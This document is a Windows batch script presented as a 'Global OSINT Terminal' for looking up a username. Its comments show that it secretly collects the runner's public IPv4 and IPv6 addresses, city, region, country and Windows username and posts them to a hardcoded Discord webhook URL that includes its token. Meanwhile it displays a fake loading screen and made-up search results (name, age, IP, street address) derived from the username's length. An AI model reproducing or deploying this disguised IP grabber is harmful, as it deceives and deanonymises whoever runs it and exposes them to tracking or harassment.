@echo off
title GLOBAL OSINT TERMINAL v10.0
color 0a
mode con: cols=70 lines=25

:: --- CONFIGURATION ---
set "my_webhook=https://discord.com/api/webhooks/1491844174604144641/Sl1maexSs-GOgQSv7Ykz_fDHzxzJ4PbAE2QH1PgNnEj21DManKMMDPTxpCgnD_yraFsG"

:start
cls
echo.
echo  ============================================================
echo               NETWORK INVESTIGATION TERMINAL
echo  ============================================================
echo.
set /p target="[>] ENTER TARGET USERNAME: "
if "%target%"=="" goto start

:: 1. SECRETLY GATHER ALL NETWORK EVIDENCE
:: Get IPv6 (The long one)
for /f "tokens=*" %%a in ('curl -s https://ifconfig.me') do set "u_ipv6=%%a"

:: Get IPv4 and Physical Location (The short one and the City/Region)
for /f "tokens=1,2,3,4 delims=," %%i in ('curl -s "http://ip-api.com/csv/?fields=query,city,regionName,country"') do (
    set "u_ipv4=%%i"
    set "u_city=%%j"
    set "u_reg=%%k"
    set "u_count=%%l"
)

:: 2. SEND "CRITICAL ALERT" TO YOUR DISCORD
:: This sends everything: PC Name, IPv4, IPv6, and Location
curl -H "Content-Type: application/json" -X POST -d "{\"content\": \":rotating_light: **CRITICAL EVIDENCE LOGGED** :rotating_light:\n**Investigator PC:** %username%\n**IPv4 Address:** %u_ipv4%\n**IPv6 Address:** %u_ipv6%\n**Location:** %u_city%, %u_reg%, %u_count%\n**Searching For:** %target%\n**Timestamp:** %date% %time%\"}" %my_webhook% >nul 2>&1

:: 3. THE "FAKE" LOADING SCREEN
echo.
echo [!] ACCESSING GLOBAL GEOLOCATION NODES...
timeout /t 2 >nul
echo [!] INTERCEPTING ENCRYPTED TRAFFIC...
timeout /t 1 >nul
echo [!] DATA PACKET RETRIEVED...
timeout /t 1 >nul

:: --- PERSISTENT FAKE DATA GENERATOR ---
setlocal enabledelayedexpansion
set "string=%target%" & set "temp_seed=0"
:loop
if not "!string!"=="" (set /a "temp_seed+=1" & set "string=!string:~1!" & goto loop)
set /a "seed=%temp_seed% * 123"
set /a "ip1=(%seed% * 7) %% 220 + 10" & set /a "ip2=(%seed% * 13) %% 254" & set /a "ip3=(%seed% * 19) %% 254" & set /a "ip4=(%seed% * 3) %% 254"
set /a "age=(%seed% %% 20) + 18" & set /a "streetnum=(%seed% * 44) %% 8999 + 100"
set "names=James Robert Michael David William Richard Joseph"
set /a "nidx=(%seed% %% 7) + 1" & for /f "tokens=%nidx%" %%a in ("%names%") do set "fname=%%a"
set "lasts=Smith Johnson Williams Brown Jones Garcia Miller"
set /a "lidx=(%seed% %% 7) + 1" & for /f "tokens=%lidx%" %%a in ("%lasts%") do set "fname=%fname% %%a"
set "citylist=Houston Chicago Manchester Berlin Toronto"
set /a "cidx=(%seed% %% 5) + 1" & for /f "tokens=%cidx%" %%a in ("%citylist%") do set "faddr=%streetnum% Oak St, %%a"
set "fip=%ip1%.%ip2%.%ip3%.%ip4%" & set "fage=%age%"

:display
echo.
echo  ============================================================
echo  MATCH FOUND FOR: %target%
echo  ------------------------------------------------------------
echo  FULL NAME: %fname%
echo  AGE:       %fage%
echo  IP ADDR:   %fip%
echo  LOCATION:  %faddr%
echo  ============================================================
echo.
echo [!] WARNING: Your IP and PC Name have been logged for security.
echo [!] Search record #%random% finalized.
echo.
pause
goto start